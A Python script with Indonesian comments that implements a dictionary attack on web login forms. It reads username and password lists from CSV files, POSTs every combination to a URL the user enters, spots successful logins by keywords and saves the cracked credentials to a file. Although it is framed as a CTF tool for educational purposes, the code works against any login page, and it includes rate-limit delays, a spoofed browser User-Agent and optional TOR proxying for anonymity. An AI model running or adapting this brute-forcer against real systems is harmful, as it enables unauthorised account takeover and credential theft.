import csv
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import time
import os
from colorama import Fore, Style, init
from tkinter import Tk, filedialog

# Inisialisasi colorama untuk Windows
init(autoreset=True)

class CTFBruteForce:
    def __init__(self, target_url, username_file, password_file):
        self.target_url = target_url
        self.username_file = username_file
        self.password_file = password_file
        self.session = self.create_session()
        self.found_credentials = []
        
    def create_session(self):
        """Membuat session dengan retry mechanism"""
        session = requests.Session()
        retry = Retry(
            total=3,
            backoff_factor=0.5,
            status_forcelist=[500, 502, 503, 504]
        )
        adapter = HTTPAdapter(max_retries=retry)
        session.mount('http://', adapter)
        session.mount('https://', adapter)
        
        # Konfigurasi untuk TOR (jika menggunakan TOR)
        # Uncomment baris di bawah jika menggunakan TOR Browser
        # session.proxies = {
        #     'http': 'socks5h://127.0.0.1:9150',
        #     'https': 'socks5h://127.0.0.1:9150'
        # }
        
        return session
    
    def load_csv(self, filename):
        """Membaca file CSV dan mengembalikan list nilai"""
        data = []
        try:
            with open(filename, 'r', encoding='utf-8') as file:
                csv_reader = csv.reader(file)
                next(csv_reader, None)  # Skip header jika ada
                for row in csv_reader:
                    if row:  # Pastikan baris tidak kosong
                        data.append(row[0].strip())
            print(f"{Fore.GREEN}[+] Berhasil memuat {len(data)} entries dari {os.path.basename(filename)}")
            return data
        except FileNotFoundError:
            print(f"{Fore.RED}[!] File tidak ditemukan: {filename}")
            return []
        except Exception as e:
            print(f"{Fore.RED}[!] Error membaca file: {str(e)}")
            return []
    
    def attempt_login(self, username, password):
        """Mencoba login dengan username dan password"""
        # SESUAIKAN dengan struktur form website CTF Anda
        # Contoh ini menggunakan POST request
        
        data = {
            'username': username,
            'password': password
            # Tambahkan field lain jika diperlukan (csrf_token, dll)
        }
        
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Content-Type': 'application/x-www-form-urlencoded'
        }
        
        try:
            response = self.session.post(
                self.target_url,
                data=data,
                headers=headers,
                timeout=10,
                allow_redirects=True
            )
            
            # SESUAIKAN kriteria sukses berdasarkan response website
            # Contoh-contoh indikator login berhasil:
            success_indicators = [
                'welcome',
                'dashboard',
                'logout',
                'success',
                'flag{',
                'HTB{',
                'correct'
            ]
            
            fail_indicators = [
                'incorrect',
                'invalid',
                'wrong',
                'failed',
                'error'
            ]
            
            response_text = response.text.lower()
            
            # Cek apakah login berhasil
            if any(indicator in response_text for indicator in success_indicators):
                if not any(indicator in response_text for indicator in fail_indicators):
                    return True, response
            
            # Cek status code
            if response.status_code == 200 and 'login' not in response_text:
                return True, response
                
        except requests.exceptions.RequestException as e:
            print(f"{Fore.YELLOW}[!] Error koneksi: {str(e)}")
            return False, None
        
        return False, None
    
    def start_attack(self, delay=0.5):
        """Memulai dictionary attack"""
        print(f"\n{Fore.CYAN}{'='*60}")
        print(f"{Fore.CYAN}CTF Dictionary Attack Tool")
        print(f"{Fore.CYAN}{'='*60}\n")
        
        print(f"{Fore.YELLOW}[*] Target URL: {self.target_url}")
        print(f"{Fore.YELLOW}[*] Loading credentials...\n")
        
        # Load username dan password dari CSV
        usernames = self.load_csv(self.username_file)
        passwords = self.load_csv(self.password_file)
        
        if not usernames or not passwords:
            print(f"{Fore.RED}[!] Tidak dapat memuat credentials. Keluar...")
            return
        
        total_attempts = len(usernames) * len(passwords)
        current_attempt = 0
        
        print(f"\n{Fore.YELLOW}[*] Total kombinasi: {total_attempts}")
        print(f"{Fore.YELLOW}[*] Memulai serangan...\n")
        
        start_time = time.time()
        
        # Nested loop untuk mencoba semua kombinasi
        for username in usernames:
            for password in passwords:
                current_attempt += 1
                
                # Progress indicator
                if current_attempt % 10 == 0:
                    progress = (current_attempt / total_attempts) * 100
                    print(f"{Fore.CYAN}[*] Progress: {progress:.2f}% ({current_attempt}/{total_attempts})")
                
                print(f"{Fore.WHITE}[{current_attempt}] Trying: {username}:{password}", end='\r')
                
                success, response = self.attempt_login(username, password)
                
                if success:
                    print(f"\n{Fore.GREEN}{'='*60}")
                    print(f"{Fore.GREEN}[+] LOGIN BERHASIL!")
                    print(f"{Fore.GREEN}[+] Username: {username}")
                    print(f"{Fore.GREEN}[+] Password: {password}")
                    print(f"{Fore.GREEN}{'='*60}\n")
                    
                    self.found_credentials.append({
                        'username': username,
                        'password': password,
                        'response_length': len(response.text) if response else 0
                    })
                    
                    # Simpan hasil ke file
                    self.save_results(username, password)
                    
                    # Optional: berhenti setelah menemukan credentials pertama
                    # return
                
                # Delay untuk menghindari rate limiting
                time.sleep(delay)
        
        elapsed_time = time.time() - start_time
        print(f"\n\n{Fore.CYAN}{'='*60}")
        print(f"{Fore.CYAN}Serangan Selesai!")
        print(f"{Fore.CYAN}{'='*60}")
        print(f"{Fore.YELLOW}[*] Total percobaan: {current_attempt}")
        print(f"{Fore.YELLOW}[*] Waktu: {elapsed_time:.2f} detik")
        print(f"{Fore.YELLOW}[*] Credentials ditemukan: {len(self.found_credentials)}")
        
        if self.found_credentials:
            print(f"\n{Fore.GREEN}[+] Valid Credentials:")
            for cred in self.found_credentials:
                print(f"{Fore.GREEN}    - {cred['username']}:{cred['password']}")
    
    def save_results(self, username, password):
        """Menyimpan hasil ke file"""
        try:
            # Simpan di folder yang sama dengan script
            output_file = os.path.join(os.getcwd(), 'found_credentials.txt')
            with open(output_file, 'a', encoding='utf-8') as f:
                f.write(f"Username: {username}\n")
                f.write(f"Password: {password}\n")
                f.write(f"Timestamp: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Target: {self.target_url}\n")
                f.write("-" * 40 + "\n")
            print(f"{Fore.GREEN}[+] Hasil disimpan ke {output_file}")
        except Exception as e:
            print(f"{Fore.RED}[!] Error menyimpan hasil: {str(e)}")


def select_file(title, initial_dir="D:\\data"):
    """Membuka dialog untuk memilih file"""
    root = Tk()
    root.withdraw()  # Sembunyikan window utama
    root.attributes('-topmost', True)  # Tampilkan dialog di atas
    
    # Cek apakah initial_dir ada, jika tidak gunakan current directory
    if not os.path.exists(initial_dir):
        initial_dir = os.getcwd()
    
    file_path = filedialog.askopenfilename(
        title=title,
        initialdir=initial_dir,
        filetypes=[("CSV files", "*.csv"), ("All files", "*.*")]
    )
    root.destroy()
    return file_path


def get_user_input():
    """Mendapatkan input dari user"""
    print(f"{Fore.MAGENTA}")
    print("""
    ╔═══════════════════════════════════════╗
    ║   CTF Dictionary Attack Tool          ║
    ║   For Educational Purposes Only       ║
    ╚═══════════════════════════════════════╝
    """)
    print(Style.RESET_ALL)
    
    # Input Target URL
    print(f"{Fore.CYAN}{'='*60}")
    print(f"{Fore.CYAN}KONFIGURASI SERANGAN")
    print(f"{Fore.CYAN}{'='*60}\n")
    
    while True:
        target_url = input(f"{Fore.YELLOW}[?] Masukkan URL Target CTF (contoh: http://10.10.10.123:8080/login): {Fore.WHITE}")
        target_url = target_url.strip()
        
        if target_url:
            # Validasi format URL dasar
            if target_url.startswith(('http://', 'https://')):
                break
            else:
                print(f"{Fore.RED}[!] URL harus dimulai dengan http:// atau https://")
        else:
            print(f"{Fore.RED}[!] URL tidak boleh kosong!")
    
    print(f"{Fore.GREEN}[+] Target URL: {target_url}\n")
    
    # Pilih file Username.csv
    print(f"{Fore.YELLOW}[?] Silakan pilih file Username.csv...")
    time.sleep(1)
    username_file = select_file("Pilih file Username.csv")
    
    if not username_file or not os.path.exists(username_file):
        print(f"{Fore.RED}[!] File username tidak dipilih atau tidak ditemukan!")
        return None, None, None
    
    print(f"{Fore.GREEN}[+] File Username: {username_file}\n")
    
    # Pilih file Password.csv
    print(f"{Fore.YELLOW}[?] Silakan pilih file Password.csv...")
    time.sleep(1)
    
    # Gunakan folder yang sama dengan username file sebagai initial dir
    username_dir = os.path.dirname(username_file)
    password_file = select_file("Pilih file Password.csv", username_dir)
    
    if not password_file or not os.path.exists(password_file):
        print(f"{Fore.RED}[!] File password tidak dipilih atau tidak ditemukan!")
        return None, None, None
    
    print(f"{Fore.GREEN}[+] File Password: {password_file}\n")
    
    # Input delay
    while True:
        try:
            delay_input = input(f"{Fore.YELLOW}[?] Delay antar request (detik) [default: 0.5]: {Fore.WHITE}")
            if delay_input.strip() == "":
                delay = 0.5
                break
            delay = float(delay_input)
            if delay >= 0:
                break
            else:
                print(f"{Fore.RED}[!] Delay harus bernilai positif!")
        except ValueError:
            print(f"{Fore.RED}[!] Input harus berupa angka!")
    
    print(f"{Fore.GREEN}[+] Delay: {delay} detik\n")
    
    # Konfirmasi
    print(f"{Fore.CYAN}{'='*60}")
    print(f"{Fore.CYAN}RINGKASAN KONFIGURASI")
    print(f"{Fore.CYAN}{'='*60}")
    print(f"{Fore.WHITE}Target URL    : {Fore.YELLOW}{target_url}")
    print(f"{Fore.WHITE}Username File : {Fore.YELLOW}{username_file}")
    print(f"{Fore.WHITE}Password File : {Fore.YELLOW}{password_file}")
    print(f"{Fore.WHITE}Delay         : {Fore.YELLOW}{delay} detik")
    print(f"{Fore.CYAN}{'='*60}\n")
    
    confirm = input(f"{Fore.YELLOW}[?] Lanjutkan serangan? (y/n): {Fore.WHITE}").lower()
    
    if confirm != 'y':
        print(f"{Fore.RED}[!] Serangan dibatalkan.")
        return None, None, None
    
    return target_url, username_file, password_file, delay


def main():
    # Dapatkan input dari user
    result = get_user_input()
    
    if result[0] is None:
        print(f"\n{Fore.RED}[!] Program dihentikan.")
        return
    
    target_url, username_file, password_file, delay = result
    
    print(f"\n{Fore.GREEN}[+] Memulai serangan...\n")
    time.sleep(1)
    
    # Inisialisasi dan jalankan attack
    bruteforcer = CTFBruteForce(target_url, username_file, password_file)
    bruteforcer.start_attack(delay=delay)
    
    print(f"\n{Fore.CYAN}[*] Program selesai. Tekan ENTER untuk keluar...")
    input()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.RED}[!] Program dihentikan oleh user (Ctrl+C)")
    except Exception as e:
        print(f"\n{Fore.RED}[!] Error: {str(e)}")
        input(f"\n{Fore.CYAN}Tekan ENTER untuk keluar...")
